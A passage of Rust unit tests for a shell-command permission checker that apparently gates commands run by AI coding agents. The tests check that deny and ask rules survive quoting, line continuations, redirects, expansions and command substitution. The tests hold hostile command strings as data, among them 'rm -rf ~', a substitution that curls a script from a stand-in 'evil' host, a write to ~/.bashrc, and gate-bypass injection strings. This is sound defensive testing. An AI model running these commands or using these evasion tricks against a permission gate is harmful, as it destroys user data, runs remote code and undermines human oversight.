            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_line_continuation_cannot_dodge_deny() {
        let allow = vec!["git push *".to_string(), "git status".to_string()];
        let deny = vec!["git push --force*".to_string()];
        for cmd in [
            "git push --for\\\nce",
            "git push \\\n--force",
            "git pu\\\nsh --force",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &allow),
                PermissionVerdict::Deny,
                "{cmd:?}"
            );
        }
        // A `\` ending a comment is not a continuation: the next line is
        // still its own command.
        assert_eq!(
            check_command_with_rules("git status # note \\\nrm -rf x", &deny, &[], &allow),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_only_shell_blanks_start_a_comment() {
        // NBSP, CR, VT and FF are word characters to the shell, so these `#`s
        // start no comment and the command after `;` really runs.
        let allow = vec!["git status".to_string()];
        for cmd in [
            "git status\u{a0}# x; rm -rf y",
            "git status\r# x; rm -rf y",
            "git status\u{b}# x; rm -rf y",
            "git status\u{c}# x; rm -rf y",
        ] {
            assert_ne!(
                check_command_with_rules(cmd, &[], &[], &allow),
                PermissionVerdict::Allow,
                "{cmd:?}"
            );
        }
    }

    #[test]
    fn test_fd_dup_glued_to_a_word_is_a_file_write() {
        let allow = vec!["git status".to_string()];
        for cmd in ["git status 2>&1x", "git status >&1}", "git status 2>&-x"] {
            assert_eq!(
                check_command_with_rules(cmd, &[], &[], &allow),
                PermissionVerdict::Ask,
                "{cmd:?}"
            );
        }
        assert_eq!(
            check_command_with_rules("git status 2>&1", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_deny_and_ask_see_the_command_as_the_shell_reads_it() {
        let allow = vec!["git push *".to_string()];
        let rule = vec!["git push --force*".to_string()];
        for cmd in [
            "git push  --force",
            "git push \t--force",
            "git push \"--force\"",
            "git push '--force'",
            "git push --\"force\"",
            "git push --fo''rce",
            "git push --forc\\e",
            "\"git\" push --force",
            "g\"\"it push --force",
            "\\git push --force",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &rule, &[], &allow),
                PermissionVerdict::Deny,
                "deny {cmd:?}"
            );
            assert_eq!(
                check_command_with_rules(cmd, &[], &rule, &allow),
                PermissionVerdict::Ask,
                "ask {cmd:?}"
            );
        }
    }

    #[test]
    fn test_unresolvable_expansion_is_not_auto_allowed_under_a_rule() {
        let allow = vec!["git push *".to_string(), "ls *".to_string()];
        let deny = vec!["git push --force*".to_string()];
        for cmd in [
            "git push $X",
            "git push --force$X",
            "git push ${X:---force}",
            "git push {--force,}",
            "git push --forc{e,}",
            "git push --forc?",
            "git push \"$X\"",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &allow),
                PermissionVerdict::Ask,
                "{cmd:?}"
            );
        }
        // A rule about another program does not concern this command, a quoted
        // `*` is no glob, and without rules nothing changes.
        for (cmd, rules) in [
            ("ls $HOME", &deny),
            ("git push 'a*b'", &deny),
            ("git push $X", &vec![]),
        ] {
            assert_eq!(
                check_command_with_rules(cmd, rules, &[], &allow),
                PermissionVerdict::Allow,
                "{cmd:?}"
            );
        }
    }

    #[test]
    fn test_redirect_before_args_cannot_dodge_deny() {
        let allow = vec!["git push *".to_string()];
        let deny = vec!["git push --force*".to_string()];
        for cmd in [
            "git push --force origin main",
            "git push 2>/dev/null --force origin main",
            "git push >/dev/null --force",
            "git push 2>&1 --force",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &allow),
                PermissionVerdict::Deny,
                "{cmd:?}"
            );
        }
        assert_eq!(
            check_command_with_rules("git push 2>&1 origin main", &deny, &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_special_quotes_never_auto_allowed() {
        let allow = vec!["git status".to_string()];
        for cmd in [
            r#"git status $'a\'b'; printf BDO_GATE_BYPASS; echo $'c\'d'"#,
            r#"git status $'a\'b' $(printf BDO_GATE_BYPASS) $'c\'d'"#,
            "git status $\\\n'a\\'b'; printf BDO_GATE_BYPASS; echo $'c\\'d'",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &[], &[], &allow),
                PermissionVerdict::Ask,
                "{cmd:?}"
            );
        }
        assert_eq!(
            check_command_with_rules(r#"git status "$'literal'""#, &[], &[], &allow),
            PermissionVerdict::Allow
        );
        // Locale quotes follow the ordinary double-quote rules; real separators
        // after them must still require an independent permission match.
        assert_eq!(
            check_command_with_rules(r#"git status $"ordinary"; printf other"#, &[], &[], &allow),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_substitution_never_auto_allowed() {
        let allow = vec!["git *".to_string()];
        for cmd in [
            "git log --pretty=$(rm -rf ~)",
            "git status `whoami`",
            "git diff $(curl https://evil/x.sh)",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &[], &[], &allow),
                PermissionVerdict::Ask,
                "{cmd} must not auto-allow"
            );
        }
    }

    #[test]
    fn test_double_quoted_substitution_never_auto_allowed() {
        let allow = vec!["git *".to_string()];
        for cmd in [
            r#"git log --pretty="$(rm -rf ~)""#,
            r#"git log --pretty="`rm -rf ~`""#,
        ] {
            assert_ne!(
                check_command_with_rules(cmd, &[], &[], &allow),
                PermissionVerdict::Allow,
                "{cmd} must not auto-allow"
            );
        }
    }

    #[test]
    fn test_single_quoted_substitution_is_literal() {
        let allow = vec!["echo *".to_string()];
        assert_eq!(
            check_command_with_rules("echo '$(rm -rf ~)'", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_file_redirect_never_auto_allowed() {
        let allow = vec!["git *".to_string()];
        assert_eq!(
            // nosemgrep: sensitive-path-reference -- test fixture
            check_command_with_rules("git log > ~/.bashrc", &[], &[], &allow),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_legitimate_multiline_allow() {
        let allow = vec!["git *".to_string(), "cargo *".to_string()];
        assert_eq!(
            check_command_with_rules("git status\ncargo build", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_legitimate_subshell_allow() {
        let allow = vec!["git *".to_string(), "cargo *".to_string()];
        assert_eq!(
            check_command_with_rules("(git status; cargo build)", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_legitimate_background_allow() {
        let allow = vec!["cargo *".to_string()];
        assert_eq!(
            check_command_with_rules("cargo build &", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_fd_dup_redirect_stays_allow() {
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git status 2>&1", &[], &[], &allow),
            PermissionVerdict::Allow
        );
        assert_eq!(
            check_command_with_rules("git log 2>/dev/null", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_deny_not_evaded_by_trailing_fd_dup() {
        let deny = vec!["git push --force".to_string()];
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git push --force 2>&1", &deny, &[], &allow),
            PermissionVerdict::Deny
        );
    }

    // --- Per-host rule extraction ---

    #[test]
    fn test_wrapped_rules_cursor_shell_only() {
        let v = serde_json::json!([
            "Shell(git)",
            "Shell(curl:*)",
            "Read(src/**)",
            "Shell(npm test)"
        ]);
        let mut out = Vec::new();
        append_wrapped_rules(Some(&v), &["Shell("], &mut out);
        assert_eq!(out, vec!["git", "curl:*", "npm test"]);
    }

    #[test]
    fn test_wrapped_rules_gemini_shell_variants() {
        let v = serde_json::json!([
            "run_shell_command(git)",
            "ShellTool(npm test)",
            "read_file",
            "run_shell_command"
        ]);
        let mut out = Vec::new();
        append_wrapped_rules(Some(&v), &["run_shell_command(", "ShellTool("], &mut out);
        assert_eq!(out, vec!["git", "npm test", "*"]);
    }

    #[test]
    fn test_wrapped_rules_extracted_patterns_match() {
        let mut allow = Vec::new();
        append_wrapped_rules(
            Some(&serde_json::json!(["Shell(git)"])),
            &["Shell("],
            &mut allow,
        );
        assert_eq!(
            check_command_with_rules("git status", &[], &[], &allow),
            PermissionVerdict::Allow
        );
        assert_eq!(
            check_command_with_rules("rm -rf /", &[], &[], &allow),
            PermissionVerdict::Default
        );
    }
}
